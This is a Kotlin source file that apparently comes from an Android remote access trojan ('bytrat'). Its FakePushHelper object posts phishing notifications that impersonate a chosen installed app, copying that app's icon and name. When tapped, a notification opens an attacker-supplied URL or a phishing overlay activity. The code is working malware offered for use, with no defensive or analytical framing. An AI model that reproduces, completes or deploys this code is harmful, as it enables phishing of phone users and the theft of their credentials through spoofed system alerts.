package com.bytrat.core.bg

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.Canvas
import android.graphics.drawable.BitmapDrawable
import android.graphics.drawable.Drawable
import android.graphics.drawable.Icon
import android.util.Base64
import android.net.Uri
import android.os.Build
import androidx.core.app.NotificationCompat
import com.bytrat.core.MainActivity
import com.bytrat.core.sms.SmsRepository.jsonEscape

/**
 * Sends phishing/fake push notifications to the Android system curtain.
 *
 * Parameters:
 * - [targetPkg] - target application package (for icon and launcher)
 * - [fromApp] - if true, the notification is completely disguised as [targetPkg]:
 * The application icon is placed both in the status bar (smallIcon) and in the card,
 * app name is shown as sender (setSubText)
 * - [clickAction] - what happens when you click:
 * "open_app" → open [targetPkg] (or fish overlay)
 * "open_url" → open [targetUrl] in browser
 * "" → old logic (url if available, otherwise application/phish)
 * - [targetUrl] — URL for the "open_url" mode
 */
object FakePushHelper {
    private const val CHANNEL_ID     = "system_alerts_priority"
    private const val CHANNEL_ID_APP = "app_notifications"

    fun show(
        context: Context,
        title: String,
        text: String,
        targetPkg: String? = null,
        targetUrl: String? = null,
        fromApp: Boolean = false,
        clickAction: String = "",
        iconData: String? = null
    ): Pair<Boolean, String> {
        val nm = context.getSystemService(Context.NOTIFICATION_SERVICE) as? NotificationManager
            ?: return false to "NotificationManager não está disponível"

        // ── Custom icon from base64 - only for fromApp mode ──────────
        val customBitmap: Bitmap? = if (fromApp) {
            iconData?.takeIf { it.isNotBlank() }?.let { data ->
                try {
                    val base64Part = if (data.contains(",")) data.substringAfter(",") else data
                    val bytes = Base64.decode(base64Part, Base64.DEFAULT)
                    BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                } catch (_: Exception) { null }
            }
        } else null

        // ── Define the sender’s icon and label (only for fromApp) ───────
        val appIcon: Bitmap? = if (fromApp) {
            customBitmap ?: if (!targetPkg.isNullOrBlank()) {
                try {
                    drawableToBitmap(context.packageManager.getApplicationIcon(targetPkg))
                } catch (_: Exception) { null }
            } else null
        } else null

        val appLabel: String? = if (fromApp && !targetPkg.isNullOrBlank()) {
            try {
                context.packageManager.getApplicationLabel(
                    context.packageManager.getApplicationInfo(targetPkg, 0)
                ).toString()
            } catch (_: Exception) { null }
        } else null

        // ── Notification channel ──────────────────────── ─────────────────────────
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channelId   = if (fromApp && appIcon != null) CHANNEL_ID_APP else CHANNEL_ID
            val channelName = if (fromApp && appLabel != null) appLabel else "Notificações do sistema"
            val channel = NotificationChannel(
                channelId,
                channelName,
                NotificationManager.IMPORTANCE_HIGH
            ).apply {
                description = "Avisos importantes de segurança"
                enableVibration(true)
                enableLights(true)
            }
            nm.createNotificationChannel(channel)
        }

        val useChannelId = if (fromApp && appIcon != null && Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
            CHANNEL_ID_APP else CHANNEL_ID

        // ──Building a notification ──────────────────────── ────────────────────────
        val builder: Any  // use Notification.Builder on O+ for complete masking
        // Stable per content: a re-push updates the same row, different pushes
        // stay distinct even within the same millisecond (F-41).
        val tag = "push|$title|$text|${targetPkg.orEmpty()}|${targetUrl.orEmpty()}|$clickAction"
        val notifId = NotificationIds.idFor(tag)

        if (fromApp && appIcon != null && Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            // Native Notification.Builder - allows setSmallIcon(Icon) with the application bitmap
            val nativeBuilder = Notification.Builder(context, useChannelId)
                // largeIcon - large icon on the left (the icon of the masked application or custom)
                .setLargeIcon(appIcon)
                // smallIcon - icon on the right in the curtain: if it’s custom, use it,
                // otherwise neutral system (so that the application icon is not duplicated on the right)
                .setSmallIcon(
                    if (customBitmap != null) Icon.createWithBitmap(customBitmap)
                    else Icon.createWithResource(context, android.R.drawable.ic_popup_reminder)
                )
                .setContentTitle(title.ifBlank { appLabel ?: "Aviso" })
                .setContentText(text)
                .setStyle(Notification.BigTextStyle().bigText(text))
                .setAutoCancel(true)
                .setPriority(Notification.PRIORITY_HIGH)

            if (appLabel != null) nativeBuilder.setSubText(appLabel)

            // PendingIntent depending on clickAction
            buildIntent(context, targetPkg, targetUrl, clickAction)?.let { intent ->
                val pi = PendingIntent.getActivity(
                    context,
                    notifId,
                    intent,
                    PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
                )
                nativeBuilder.setContentIntent(pi)
            }

            return try {
                nm.notify(notifId, nativeBuilder.build())
                true to ""
            } catch (e: SecurityException) {
                false to "Sem permissão POST_NOTIFICATIONS"
            } catch (e: Exception) {
                false to (e.message ?: e.javaClass.simpleName)
            }
        }

        // ── Fallback: Compat Builder (old Android, or fromApp=false) ──────
        val compatBuilder = NotificationCompat.Builder(context, useChannelId)
            .setContentTitle(title)
            .setContentText(text)
            .setStyle(NotificationCompat.BigTextStyle().bigText(text))
            .setPriority(NotificationCompat.PRIORITY_HIGH)
            .setDefaults(NotificationCompat.DEFAULT_ALL)
            .setAutoCancel(true)

        if (appIcon != null) {
            compatBuilder.setLargeIcon(appIcon)
            if (appLabel != null) compatBuilder.setSubText(appLabel)
        }

        // SmallIcon - neutral: the application icon is already on the left (largeIcon), no need to duplicate it on the right
        if (customBitmap != null) {
            try { compatBuilder.setSmallIcon(android.R.drawable.ic_menu_gallery) } catch (_: Exception) {
                compatBuilder.setSmallIcon(android.R.drawable.ic_dialog_info)
            }
        } else {
            compatBuilder.setSmallIcon(android.R.drawable.ic_dialog_info)
        }

        // PendingIntent
        try {
            buildIntent(context, targetPkg, targetUrl, clickAction)?.let { intent ->
                val pi = PendingIntent.getActivity(
                    context,
                    notifId,
                    intent,
                    PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
                )
                compatBuilder.setContentIntent(pi)
            }
        } catch (_: Exception) {}

        return try {
            nm.notify(notifId, compatBuilder.build())
            true to ""
        } catch (e: SecurityException) {
            false to "Sem permissão POST_NOTIFICATIONS"
        } catch (e: Exception) {
            false to (e.message ?: e.javaClass.simpleName)
        }
    }

    /**
     * Builds an Intent for PendingIntent according to the specified [clickAction]:
     * - "open_url" → ACTION_VIEW with [targetUrl]
     * - "open_app" → getLaunchIntentForPackage([targetPkg]) or fish activity
     * - "" → old logic: url if specified, otherwise application/phish
     */
    private fun buildIntent(
        context: Context,
        targetPkg: String?,
        targetUrl: String?,
        clickAction: String
    ): Intent? {
        val action = clickAction.ifBlank {
            // Old logic: url → open_url, pkg → open_app
            when {
                !targetUrl.isNullOrBlank() -> "open_url"
                !targetPkg.isNullOrBlank() -> "open_app"
                else -> ""
            }
        }

        return when (action) {
            "open_url" -> {
                val url = targetUrl?.takeIf { it.isNotBlank() } ?: return null
                Intent(Intent.ACTION_VIEW, Uri.parse(url)).apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }
            }
            "open_self" -> {
                Intent(context, MainActivity::class.java).apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
                }
            }
            "open_permissions" -> {
                Intent(context, MainActivity::class.java).apply {
                    putExtra("open_permissions", true)
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
                }
            }
            "open_app" -> {
                if (!targetPkg.isNullOrBlank()) {
                    context.packageManager.getLaunchIntentForPackage(targetPkg)?.apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
                    } ?: if (PhishOverlayManager.html.isNotBlank()) {
                        Intent(context, PhishActivity::class.java).apply {
                            putExtra(PhishActivity.EXTRA_PKG, targetPkg)
                            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_NO_ANIMATION)
                        }
                    } else null
                } else if (PhishOverlayManager.html.isNotBlank()) {
                    Intent(context, PhishActivity::class.java).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_NO_ANIMATION)
                    }
                } else null
            }
            else -> null
        }
    }

    private fun drawableToBitmap(drawable: Drawable): Bitmap? {
        if (drawable is BitmapDrawable && drawable.bitmap != null) {
            return drawable.bitmap
        }
        val width  = if (drawable.intrinsicWidth  > 0) drawable.intrinsicWidth  else 96
        val height = if (drawable.intrinsicHeight > 0) drawable.intrinsicHeight else 96
        val bitmap = Bitmap.createBitmap(width, height, Bitmap.Config.ARGB_8888)
        val canvas = Canvas(bitmap)
        drawable.setBounds(0, 0, canvas.width, canvas.height)
        drawable.draw(canvas)
        return bitmap
    }
}
